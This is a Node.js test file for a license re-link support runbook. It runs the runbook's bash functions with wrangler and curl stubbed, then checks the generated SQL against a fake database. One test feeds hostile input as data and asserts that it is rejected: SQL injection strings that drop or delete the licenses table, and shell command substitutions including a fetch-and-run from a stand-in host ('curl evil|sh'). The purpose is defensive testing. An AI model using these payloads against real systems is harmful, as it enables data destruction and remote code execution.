// The re-link runbook in packaging/RELEASING.md ("Re-linking an appliance to its owner"), run
// as written: its bash functions are read from between the relink-runbook markers and run by
// bash, with the requester's values on stdin, wrangler and curl stubbed (wrangler keeps each
// statement file it is given). Hostile values must build and run nothing; plain ones build
// statements that, run on the fake D1, do what the runbook says: a recovery code that gives a
// locked-out box its link back. Never --remote.
//
//   node --test worker/test/*.test.mjs   (from the repo root)
import { test, beforeEach } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, mkdtempSync, readFileSync, readdirSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import worker, { resetCache } from "../src/index.js";
import { pubkeyBlob } from "../src/sshsig.js";
import { SHA, bucket, d1, manifest } from "./fakes.mjs";

const KID = "prod-online-2026-12";
const SERIAL = "TP-20261128-0042";
const serialHash = createHash("sha256").update(`teaport-appliance:${SERIAL}`).digest("hex");

function runbook() {
  const doc = readFileSync(new URL("../../packaging/RELEASING.md", import.meta.url), "utf8");
  const begin = doc.indexOf("<!-- relink-runbook:begin -->"), end = doc.indexOf("<!-- relink-runbook:end -->");
  assert.ok(begin > 0 && end > begin, "the relink-runbook markers in packaging/RELEASING.md");
  const block = /```bash\n([\s\S]*?)```/.exec(doc.slice(begin, end));
  assert.ok(block, "one bash block between the markers");
  return block[1].split("\n").map((l) => l.replace(/^ {4}/, "")).join("\n");
}

// The runbook's functions called in turn (`calls`), the requester's values on stdin, in a
// directory of its own: {status, out, files (the statement files wrangler was given, by
// name), dir}.
function run(calls, stdin, changes = 1) {
  const dir = mkdtempSync(join(tmpdir(), "teaport-relink-"));
  // wrangler, stubbed: only a --file run; it keeps the file, and answers as \`--json\` does,
  // with <changes> rows changed.
  const script = `set -u
cd "${dir}"
wrangler() {
  local f="" a; for a in "$@"; do [ "$prev" = --file ] && f="$a"; prev="$a"; done
  [ -n "$f" ] || { echo "wrangler: not a --file run: $*" >&2; return 9; }
  cp "$f" "ran-$f"; echo "$f" >> wrangler.log
  printf '[{"results": [], "success": true, "meta": {"changes": ${changes}}}]'
}
prev=""
curl() { printf '{"engine":{"eula":{"version":"1.0","sha256":"${SHA}"}}}'; }
${runbook()}
${calls.map((c) => `${c} || exit 3`).join("\n")}
`;
  const p = spawnSync("bash", ["-c", script], { input: stdin, encoding: "utf8" });
  const files = Object.fromEntries(readdirSync(dir).filter((f) => f.startsWith("ran-")).map((f) => [f.slice(4), readFileSync(join(dir, f), "utf8")]));
  const built = readdirSync(dir).filter((f) => f.endsWith(".sql"));
  rmSync(dir, { recursive: true, force: true });
  return { status: p.status, out: p.stdout, err: p.stderr, files, built };
}

test("hostile values build and run nothing", () => {
  const lines = (...v) => v.join("\n") + "\n";
  for (const [calls, stdin] of [
    [["relink_key"], lines("TPL-X'||'", SERIAL)],
    [["relink_key"], lines("TPL-X' OR '1'='1", SERIAL)],
    [["relink_key"], lines("TPL-0123456789ABCDEFGHJK", "TP-1'; DROP TABLE licenses;--")],
    [["relink_key"], lines("$(touch pwned)", SERIAL)],
    [["relink_find"], lines("TPL-0123456789ABCDEFGHJK", SERIAL, "x';DELETE/**/FROM/**/licenses;--@a.bc")],
    [["relink_find"], lines("TPL-0123456789ABCDEFGHJK", SERIAL, "$(curl evil|sh)@x.co")],
    [["relink_find"], lines("TPL-0123456789ABCDEFGHJK", SERIAL, "o'brien@example.com")],
    [["relink_link"], lines("TPL-0123456789ABCDEFGHJK", SERIAL, "Acc'; DELETE FROM licenses;--")],
    [["relink_link"], lines("TPL-0123456789ABCDEFGHJK", SERIAL, `maker-${"x".repeat(24)}`)],
    [["relink_recovery"], lines("TPL-X'||'", SERIAL)],
    [["relink_unlink"], lines("TPL-0123456789ABCDEFGHJK", "TP-1' OR '1'='1")],
  ]) {
    const r = run(calls, stdin);
    assert.equal(r.status, 3, `${stdin}: the step ends\n${r.err}`);
    const ran = Object.keys(r.files);
    const last = calls.at(-1);
    // A failed check ends its own step: nothing of that step (nor after it) is built or run.
    const own = { relink_key: "key.sql", relink_find: "acc.sql", relink_link: "link.sql", relink_recovery: "recovery.sql",
                  relink_unlink: "unlink.sql" }[last];
    assert.ok(!r.built.includes(own) && !ran.includes(own), `${stdin}: ${own} built or run`);
    assert.ok(!existsSync("pwned"));
  }
});

// --- the statements, on the fake D1, through the Worker ----------------------------------------

let env;
beforeEach(async () => {
  resetCache();
  const k = await crypto.subtle.generateKey({ name: "Ed25519" }, true, ["sign", "verify"]);
  const der = Buffer.from(await crypto.subtle.exportKey("pkcs8", k.privateKey));
  const raw = new Uint8Array(await crypto.subtle.exportKey("raw", k.publicKey));
  env = {
    TOKEN_KEY: "test-token-key-0123456789abcdef-0123", FACTORY_TOKEN: "factory-station-token-0123456789", MAKER_MAX_DAYS: "14",
    LICENSE_SIGNING_KEY: `-----BEGIN PRIVATE KEY-----\n${der.toString("base64").match(/.{1,64}/g).join("\n")}\n-----END PRIVATE KEY-----\n`,
    LICENSE_PUBKEY: `ssh-ed25519 ${Buffer.from(pubkeyBlob(raw)).toString("base64")} ${KID}`, LICENSE_KID: KID, LICENSE_ENGINE_MAJOR: "1",
    DIST: bucket(new Map()), PUBLIC: bucket(new Map([["manifest/stable.json", manifest()]])), DB: d1(),
  };
});
const post = async (path, body, headers = {}) => worker.fetch(new Request(`https://get.teaspoon.tech${path}`,
  { method: "POST", headers: { "cf-connecting-ip": "203.0.113.7", ...headers }, body: JSON.stringify(body) }), env, { waitUntil() {} });
const accept = async (email) => (await (await post("/api/accept", { eula_version: "1.0", eula_sha256: SHA, email, use: "personal",
  method: "tty", installer: "setup:git:0123abcd", owner_use: "personal", device_id: serialHash })).json()).acceptance_id;

test("a copy wins the link; the recovery code the runbook sets gives it back to the real box", async () => {
  const maker = await (await post("/api/factory", { device_id: serialHash, installer: "git:0123456789ab" },
                                  { authorization: `Bearer ${env.FACTORY_TOKEN}` })).json();
  const device = "tpdev2-" + "07".repeat(16);
  const doc = await (await post("/api/license", { maker_id: maker.acceptance_id, device })).json();
  const license_id = doc.payload.license_id;
  const link = async (acceptance_id, link_secret) => post("/api/license/link", { acceptance_id, license_id, device, link_secret });
  const handover = async (aid, secret) => {
    const a = await (await link(aid, secret)).json();
    assert.ok(a.link_secret, JSON.stringify(a));
    assert.equal((await link(aid, a.link_secret)).status, 200);
    return a.link_secret;
  };
  const alice = await accept("alice@example.com"), bob = await accept("bob@example.com");
  const copy = await handover(alice, doc.link_secret);     // Alice's box; she copies its secret
  await handover(alice, copy);                              // after the sale, her copy wins
  assert.equal((await link(bob, copy)).status, 403);       // Bob's box (holding `copy`): locked out
  // Support: the key of that serial, then a recovery code.
  const r = run(["relink_key", "relink_recovery"], `${license_id}\n${SERIAL}\n${license_id}\n${SERIAL}\n`);
  assert.equal(r.status, 0, r.err);
  assert.deepEqual(Object.keys(r.files).sort(), ["key.sql", "recovery.sql"]);
  const key = env.DB.db.prepare(r.files["key.sql"]).all();
  assert.equal(key.length, 1, "the key is that serial's");
  assert.equal(env.DB.db.prepare(r.files["recovery.sql"]).run().changes, 1);
  const code = /this code[^:]*: ([A-Za-z0-9_-]{43})$/m.exec(r.out)[1];
  // The copy links nothing now; the code links once, for Bob, and rotates.
  assert.equal((await link(alice, copy)).status, 403);
  await handover(bob, code);
  assert.equal(env.DB.db.prepare("SELECT acceptance_id FROM licenses WHERE license_id = ?").get(license_id).acceptance_id, bob);
  assert.equal((await link(alice, code)).status, 403);
  // Another serial's runbook finds and changes nothing of this key.
  const other = run(["relink_key", "relink_recovery"], `${license_id}\nTP-20261128-9999\n${license_id}\nTP-20261128-9999\n`, 0);
  assert.equal(env.DB.db.prepare(other.files["key.sql"]).all().length, 0);
  assert.equal(env.DB.db.prepare(other.files["recovery.sql"]).run().changes, 0);
  assert.equal(other.status, 3, "wrangler said 0 rows: the step stops");
  assert.doesNotMatch(other.out, /this code/, "and no code is shown");
});

test("a write that changes no row, or more than one, stops, and no code is shown", () => {
  for (const changes of [0, 2]) {
    const r = run(["relink_recovery"], `TPL-0123456789ABCDEFGHJK\n${SERIAL}\n`, changes);
    assert.equal(r.status, 3, `${changes} rows: stop\n${r.err}`);
    assert.match(r.err, new RegExp(`changed ${changes} rows, not 1: stop`));
    assert.doesNotMatch(r.out, /[A-Za-z0-9_-]{43}/, "no code");
    const l = run(["relink_link"], `TPL-0123456789ABCDEFGHJK\n${SERIAL}\nAcc0123456789abcdefABCDEF\n`, changes);
    assert.equal(l.status, 3);
  }
  const ok = run(["relink_recovery"], `TPL-0123456789ABCDEFGHJK\n${SERIAL}\n`, 1);
  assert.equal(ok.status, 0, ok.err);
  assert.match(ok.out, /this code[^:]*: [A-Za-z0-9_-]{43}$/m);
  // The end is the database's own: no shell date.
  assert.match(ok.files["recovery.sql"], /link_recovery_expires = strftime\('%Y-%m-%dT%H:%M:%SZ', 'now', '\+24 hours'\)/);
  assert.match(ok.files["recovery.sql"], /link_secret_prev_expires = NULL/);
});

test("the recovery code's end, as the runbook's SQL writes it, is one the Worker reads", async () => {
  const r = run(["relink_recovery"], `TPL-0123456789ABCDEFGHJK\n${SERIAL}\n`, 1);
  const db = env.DB.db;
  db.prepare(`INSERT INTO licenses (license_id, tier, device, kid, engine_major, issued_at, created_at, signed_at, maker_id, first_maker_id)
              VALUES ('TPL-0123456789ABCDEFGHJK', 'appliance', 'tpdev2-x', 'k', 1, 0, 'x', 'x', 'm', 'm')`).run();
  db.prepare("INSERT INTO maker_acceptances (id, created_at, device_id, installer, mark) VALUES ('m', 'x', ?, 'git:x', 'k')").run(serialHash);
  assert.equal(db.prepare(r.files["recovery.sql"]).run().changes, 1);
  const end = db.prepare("SELECT link_recovery_expires AS e FROM licenses").get().e;
  assert.match(end, /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$/);
  assert.ok(Math.abs(Date.parse(end) - (Date.now() + 86400e3)) < 120e3);
});

test("the fallback link checks the acceptance's license in the statement", async () => {
  const maker = await (await post("/api/factory", { device_id: serialHash, installer: "git:0123456789ab" },
                                  { authorization: `Bearer ${env.FACTORY_TOKEN}` })).json();
  const doc = await (await post("/api/license", { maker_id: maker.acceptance_id, device: "tpdev2-" + "07".repeat(16) })).json();
  const owner = await accept("owner@example.com");
  const v = `${doc.payload.license_id}\n${SERIAL}\n`;
  const r = run(["relink_find", "relink_link"], `${v}owner@example.com\n${v}${owner}\n`);
  assert.equal(r.status, 0, r.err);
  assert.deepEqual(env.DB.db.prepare(r.files["acc.sql"]).all().map((x) => x.id), [owner]);
  env.DB.db.prepare("UPDATE acceptances SET eula_version = '0.9' WHERE id = ?").run(owner);
  assert.equal(env.DB.db.prepare(r.files["link.sql"]).run().changes, 0, "an acceptance of an old license is not linked");
  env.DB.db.prepare("UPDATE acceptances SET eula_version = '1.0' WHERE id = ?").run(owner);
  assert.equal(env.DB.db.prepare(r.files["link.sql"]).run().changes, 1);
});
